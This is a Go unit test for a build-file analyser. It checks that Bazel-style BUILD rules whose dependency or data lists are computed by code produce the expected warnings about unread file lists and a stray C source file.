func TestBuildCodeSeesEveryListOfFiles(t *testing.T) {
	t.Parallel()

	const (
		spare  = "extra/a.c"
		beside = "foreign library extra/a.c:0 C source"
	)

	check(t, map[string]expected{
		"procedural macros made by code": {
			files: map[string]string{
				rootBuild: rulesLoad + "rattle_library(name = \"a\", proc_macro_deps = [make()])\n",
				spare:     "",
			},
			want: []string{
				beside,
				"unread library BUILD.bazel:2 this line makes a file list with code, " +
					"so we could not read which files are in it",
			},
		},
		"an alias of what code makes": {
			files: map[string]string{
				rootBuild: rulesLoad + "rattle_library(name = \"a\", deps = [\":x\"])\nalias(name = \"x\", actual = \":\" + N)\n",
				spare:     "",
			},
			want: []string{beside},
		},
		"data of what code makes": {
			files: map[string]string{
				rootBuild: rulesLoad + "rattle_library(name = \"a\", compile_data = [\":\" + N])\n",
				spare:     "",
			},
			want: []string{beside},
		},
	})
}
